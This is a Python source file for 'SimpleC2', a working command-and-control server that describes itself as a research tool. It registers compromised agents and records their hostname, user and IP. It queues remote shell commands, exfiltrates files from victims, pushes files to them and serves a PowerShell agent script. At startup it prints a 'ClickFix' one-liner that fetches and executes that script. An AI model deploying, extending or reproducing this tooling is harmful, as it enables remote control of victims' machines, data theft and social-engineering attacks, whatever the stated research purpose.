#!/usr/bin/env python3
"""
SimpleC2 Server - Research Project
A minimal C2 server for authorized security research and detection testing.

Usage:
    python3 server.py --port 8443

Operator commands (interactive CLI after startup):
    agents                          List registered agents
    use <id>                        Select an agent
    exec <command>                  Run a command on the selected agent
    upload <path_on_agent>          Exfiltrate a file FROM the agent
    download <server_file> <dest>   Send a file TO the agent
    results                         View task results from selected agent
    back                            Deselect current agent
    exit                            Shut down the server
"""

import http.server
import json
import os
import threading
import time
import uuid
import socket
import argparse
from urllib.parse import urlparse

# ---------------------------------------------------------------------------
# Global state
# ---------------------------------------------------------------------------
_agents_lock = threading.Lock()
_agents = {}          # agent_id -> agent dict
_uploads_dir = None
_script_path = None


# ---------------------------------------------------------------------------
# HTTP handler
# ---------------------------------------------------------------------------
class C2Handler(http.server.BaseHTTPRequestHandler):
    """Handles all HTTP requests from agents and operator."""

    # --- helpers -----------------------------------------------------------
    def log_message(self, fmt, *args):
        pass  # suppress default stderr logging

    def _send_json(self, code, data):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _send_text(self, code, text):
        body = text.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    # --- GET ---------------------------------------------------------------
    def do_GET(self):
        path = urlparse(self.path).path

        # Serve the agent script (with server URL injected)
        if path == "/script.ps1":
            try:
                with open(_script_path, "r") as f:
                    content = f.read()
                host = self.headers.get("Host", "localhost")
                content = content.replace("__SERVER_URL__", f"http://{host}")
                self._send_text(200, content)
                print(f"\r[*] Script served to {self.client_address[0]}          ")
            except Exception as e:
                self._send_json(500, {"error": str(e)})
            return

        # Poll for tasks
        if path.startswith("/api/tasks/"):
            agent_id = path.rsplit("/", 1)[-1]
            with _agents_lock:
                if agent_id not in _agents:
                    self._send_json(404, {"error": "unknown agent"})
                    return
                agent = _agents[agent_id]
                agent["last_seen"] = time.time()
                tasks = agent["tasks"]
                agent["tasks"] = []
            self._send_json(200, {"tasks": tasks})
            return

        # Agent downloads a file from the server
        if path.startswith("/api/download/"):
            parts = path.split("/")
            # /api/download/{agent_id}/{filename}
            if len(parts) >= 5:
                agent_id, filename = parts[3], parts[4]
                filepath = os.path.join(_uploads_dir, filename)
                if os.path.isfile(filepath):
                    with open(filepath, "rb") as f:
                        data = f.read()
                    import base64
                    b64 = base64.b64encode(data).decode()
                    self._send_json(200, {"filename": filename, "data": b64})
                else:
                    self._send_json(404, {"error": "file not found"})
            else:
                self._send_json(400, {"error": "bad request"})
            return

        # List agents (optional web view)
        if path == "/api/agents":
            with _agents_lock:
                out = []
                for aid, a in _agents.items():
                    out.append({
                        "id": aid,
                        "hostname": a.get("hostname"),
                        "ip": a.get("ip"),
                        "user": a.get("user"),
                        "os": a.get("os"),
                        "last_seen": a.get("last_seen"),
                    })
            self._send_json(200, {"agents": out})
            return

        self._send_json(404, {"error": "not found"})

    # --- POST --------------------------------------------------------------
    def do_POST(self):
        path = urlparse(self.path).path
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length) if length else b""

        # Agent registration
        if path == "/api/register":
            try:
                data = json.loads(raw)
                agent_id = uuid.uuid4().hex[:8]
                with _agents_lock:
                    _agents[agent_id] = {
                        "hostname": data.get("hostname", "unknown"),
                        "ip": self.client_address[0],
                        "user": data.get("user", "unknown"),
                        "os": data.get("os", "unknown"),
                        "last_seen": time.time(),
                        "tasks": [],
                        "results": [],
                    }
                print(
                    f"\r[+] New agent: {agent_id}  "
                    f"({data.get('hostname', '?')}\\{data.get('user', '?')} "
                    f"@ {self.client_address[0]})          "
                )
                self._send_json(200, {"id": agent_id})
            except Exception as e:
                self._send_json(400, {"error": str(e)})
            return

        # Agent submits task results
        if path.startswith("/api/results/"):
            agent_id = path.rsplit("/", 1)[-1]
            try:
                data = json.loads(raw)
                with _agents_lock:
                    if agent_id not in _agents:
                        self._send_json(404, {"error": "unknown agent"})
                        return
                    _agents[agent_id]["results"].append(data)
                    _agents[agent_id]["last_seen"] = time.time()
                tid = data.get("task_id", "?")
                result = data.get("result", "")
                preview = result[:200] + "..." if len(result) > 200 else result
                print(f"\r[*] Result from {agent_id} (task {tid}): {preview}          ")
                self._send_json(200, {"status": "ok"})
            except Exception as e:
                self._send_json(400, {"error": str(e)})
            return

        # Agent uploads a file
        if path.startswith("/api/upload/"):
            agent_id = path.rsplit("/", 1)[-1]
            try:
                import base64
                data = json.loads(raw)
                filename = data.get("filename", "unknown")
                file_data = base64.b64decode(data.get("data", ""))
                filepath = os.path.join(_uploads_dir, filename)
                with open(filepath, "wb") as f:
                    f.write(file_data)
                with _agents_lock:
                    if agent_id in _agents:
                        _agents[agent_id]["last_seen"] = time.time()
                print(
                    f"\r[+] File from {agent_id}: {filename} "
                    f"({len(file_data)} bytes)          "
                )
                self._send_json(200, {"status": "ok"})
            except Exception as e:
                self._send_json(400, {"error": str(e)})
            return

        self._send_json(404, {"error": "not found"})


# ---------------------------------------------------------------------------
# Operator CLI
# ---------------------------------------------------------------------------
def operator_cli():
    """Interactive operator console."""
    current = None

    print("\n" + "=" * 60)
    print("  SimpleC2 - Operator Console")
    print("  Type 'help' for available commands")
    print("=" * 60)

    while True:
        try:
            prompt = f"\n[c2:{current}]> " if current else "\n[c2]> "
            line = input(prompt).strip()
            if not line:
                continue

            parts = line.split()
            cmd = parts[0].lower()

            # --- help -----------------------------------------------------
            if cmd == "help":
                print(
                    """
  agents                           List all registered agents
  use <id>                         Select an agent to interact with
  exec <command>                   Execute a shell command on the agent
  upload <path_on_agent>           Exfiltrate a file FROM the agent
  download <server_file> <dest>    Send a file TO the agent (writes to <dest>)
  results                          View task results from selected agent
  back                             Deselect current agent
  exit                             Shut down the server"""
                )

            # --- agents ---------------------------------------------------
            elif cmd == "agents":
                with _agents_lock:
                    if not _agents:
                        print("No agents registered.")
                    else:
                        now = time.time()
                        print(
                            f"\n{'ID':<10} {'Hostname':<20} "
                            f"{'IP':<16} {'User':<16} {'Age'}"
                        )
                        print("-" * 80)
                        for aid, a in _agents.items():
                            age = int(now - a["last_seen"])
                            print(
                                f"{aid:<10} {a['hostname']:<20} "
                                f"{a['ip']:<16} {a['user']:<16} {age}s ago"
                            )

            # --- use ------------------------------------------------------
            elif cmd == "use" and len(parts) >= 2:
                aid = parts[1]
                with _agents_lock:
                    if aid in _agents:
                        current = aid
                        a = _agents[aid]
                        print(
                            f"Selected agent {aid}: "
                            f"{a['hostname']}\\{a['user']} @ {a['ip']}"
                        )
                    else:
                        print(f"Agent {aid} not found.")

            # --- back -----------------------------------------------------
            elif cmd == "back":
                current = None

            # --- exec -----------------------------------------------------
            elif cmd == "exec":
                if not current:
                    print("Select an agent first: use <id>")
                    continue
                command = line[len("exec"):].strip()
                if not command:
                    print("Usage: exec <command>")
                    continue
                tid = uuid.uuid4().hex[:8]
                with _agents_lock:
                    _agents[current]["tasks"].append(
                        {"id": tid, "type": "exec", "command": command}
                    )
                print(f"Task {tid} queued (exec: {command})")

            # --- upload (agent -> server) ---------------------------------
            elif cmd == "upload":
                if not current:
                    print("Select an agent first: use <id>")
                    continue
                if len(parts) < 2:
                    print("Usage: upload <path_on_agent>")
                    continue
                agent_path = line[len("upload"):].strip()
                tid = uuid.uuid4().hex[:8]
                with _agents_lock:
                    _agents[current]["tasks"].append(
                        {"id": tid, "type": "upload", "path": agent_path}
                    )
                print(f"Task {tid} queued (upload: {agent_path})")

            # --- download (server -> agent) -------------------------------
            elif cmd == "download":
                if not current:
                    print("Select an agent first: use <id>")
                    continue
                if len(parts) < 3:
                    print("Usage: download <server_file> <path_on_agent>")
                    continue
                server_file = parts[1]
                dest_path = line[len("download "):].split(None, 1)[1] if " " in line[len("download "):] else parts[2]
                # check file exists
                candidate = os.path.join(_uploads_dir, server_file)
                if not os.path.isfile(candidate):
                    if os.path.isfile(server_file):
                        candidate = server_file
                    else:
                        print(f"File not found on server: {server_file}")
                        continue
                tid = uuid.uuid4().hex[:8]
                with _agents_lock:
                    _agents[current]["tasks"].append(
                        {
                            "id": tid,
                            "type": "download",
                            "filename": os.path.basename(candidate),
                            "path": dest_path,
                        }
                    )
                print(
                    f"Task {tid} queued "
                    f"(download: {os.path.basename(candidate)} -> {dest_path})"
                )

            # --- results --------------------------------------------------
            elif cmd == "results":
                if not current:
                    print("Select an agent first: use <id>")
                    continue
                with _agents_lock:
                    results = _agents[current]["results"]
                    if not results:
                        print("No results yet.")
                    else:
                        for r in results:
                            tid = r.get("task_id", "?")
                            rtype = r.get("type", "?")
                            result = r.get("result", "")
                            print(f"\n--- Task {tid} ({rtype}) ---")
                            print(result)
                        _agents[current]["results"] = []

            # --- exit -----------------------------------------------------
            elif cmd in ("exit", "quit"):
                print("Shutting down server...")
                os._exit(0)

            else:
                print(f"Unknown command: {cmd}. Type 'help'.")

        except EOFError:
            print("\nShutting down server...")
            os._exit(0)
        except KeyboardInterrupt:
            print("  (press Ctrl+C again or type 'exit' to quit)")
        except Exception as e:
            print(f"Error: {e}")


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    global _uploads_dir, _script_path

    parser = argparse.ArgumentParser(description="SimpleC2 Server")
    parser.add_argument("--host", default="0.0.0.0", help="Bind address")
    parser.add_argument("--port", type=int, default=8443, help="Listen port")
    parser.add_argument(
        "--script",
        default=None,
        help="Path to agent.ps1 (default: ../agent/agent.ps1)",
    )
    args = parser.parse_args()

    base_dir = os.path.dirname(os.path.abspath(__file__))
    _uploads_dir = os.path.join(base_dir, "uploads")
    os.makedirs(_uploads_dir, exist_ok=True)

    _script_path = args.script or os.path.join(base_dir, "..", "agent", "agent.ps1")
    if not os.path.isfile(_script_path):
        print(f"[!] Agent script not found at {_script_path}")
        return

    # Determine local IP for display
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ip = s.getsockname()[0]
        s.close()
    except Exception:
        local_ip = "127.0.0.1"

    httpd = http.server.HTTPServer((args.host, args.port), C2Handler)

    print(f"\n[+] SimpleC2 server listening on {args.host}:{args.port}")
    print(f"[+] Uploads directory: {_uploads_dir}")
    print(f"[+] Agent script: {_script_path}")
    print(f"\n[+] ClickFix deployment command:")
    print(f"    irm http://{local_ip}:{args.port}/script.ps1 | iex")

    # Run HTTP server in a daemon thread
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()

    # Operator CLI runs in the main thread
    operator_cli()


if __name__ == "__main__":
    main()
